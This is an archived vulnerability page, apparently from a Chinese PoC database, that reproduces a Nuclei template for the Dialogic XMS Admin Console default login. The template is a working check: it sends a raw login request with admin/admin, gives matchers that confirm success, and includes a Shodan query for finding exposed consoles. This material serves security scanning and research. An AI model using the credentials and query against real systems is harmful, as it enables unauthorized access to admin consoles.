---
title: 'dialogic-xms-default-login: Dialogic XMS Admin Console - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Dialogic XMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dialogic/dialogic-xms-default-login.yaml
biupoc_url: https://poc.biu.life/ti/HmIv7WsVQR79zDL2XH8IBfsdquubTKOL-WWNcNt4f8cn4ycV3xJjQaXoI-Q4tw2elSCw348yKlTMk-DdLSDFr6GRsJYd9VPv2Eu7vU6jGzo
references:
- https://www.dialogic.com/webhelp/XMS/2.0/XMS_InstallConfig/login_to_the_console.htm
- https://www.dialogic.com/webhelp/XMS/2.0/XMS_QuickStart/configuring_xms.htm
- https://www.dialogic.com/webhelp/XMS/2.0/XMS_InstallConfig/using_the_powermedia_xms_admin_console.htm
- https://www.icg.com.tw/newICG/p_1_3/file/XMS_QuickStart.pdf
- https://s4e.io/tools/dialogic-xms-default-login-scanner
- https://www.dialogic.com/webhelp/XMS/2.3/XMS_InstallConfig.pdf
- https://d3adend.org/blog/posts/dialogic-powermedia-xms-multiple-vulnerabilities/
- https://www.dialogic.com/webhelp/XMS/3.3/XMS_InstallConfig.pdf
- https://raw.githubusercontent.com/nnposter/nndefaccts/master/http-default-accounts-fingerprints-nndefaccts.lua
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
---

# dialogic-xms-default-login: Dialogic XMS Admin Console - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HmIv7WsVQR79zDL2XH8IBfsdquubTKOL-WWNcNt4f8cn4ycV3xJjQaXoI-Q4tw2elSCw348yKlTMk-DdLSDFr6GRsJYd9VPv2Eu7vU6jGzo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dialogic XMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dialogic XMS Admin Console was using default credentials and it was discovered.

## PoC

```yaml
id: dialogic-xms-default-login

info:
  name: Dialogic XMS Admin Console - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Dialogic XMS Admin Console was using default credentials and it was discovered.
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Dialogic XMS Admin Console"
  tags: dialogic,admin,default-login,vuln

http:
  - raw:
      - |
        POST /index.php/verifyLogin/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        usernameId={{username}}&passwordId={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'DialogicDojo'
          - 'userId">user:'
          - 'var downloads'
          - 'onclick="logout'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a0047304502200b25a677f4ec50ee7a298f91eead07cb655c4b239099faadb44fee777d468bd8022100cc70064109ad46efc59d82f5122eee81b6bc7d73a2a987b656789fc1824bae86:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dialogic-xms-default-login-dialogic-xms-admin-console-default-login.yaml`](../../pocs/2025/2025_dialogic-xms-default-login-dialogic-xms-admin-console-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/dialogic/dialogic-xms-default-login.yaml
- https://www.dialogic.com/webhelp/XMS/2.0/XMS_InstallConfig/login_to_the_console.htm
- https://www.dialogic.com/webhelp/XMS/2.0/XMS_QuickStart/configuring_xms.htm
- https://www.dialogic.com/webhelp/XMS/2.0/XMS_InstallConfig/using_the_powermedia_xms_admin_console.htm
- https://www.icg.com.tw/newICG/p_1_3/file/XMS_QuickStart.pdf
- https://s4e.io/tools/dialogic-xms-default-login-scanner
- https://www.dialogic.com/webhelp/XMS/2.3/XMS_InstallConfig.pdf
- https://d3adend.org/blog/posts/dialogic-powermedia-xms-multiple-vulnerabilities/
- https://www.dialogic.com/webhelp/XMS/3.3/XMS_InstallConfig.pdf
- https://raw.githubusercontent.com/nnposter/nndefaccts/master/http-default-accounts-fingerprints-nndefaccts.lua
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.1
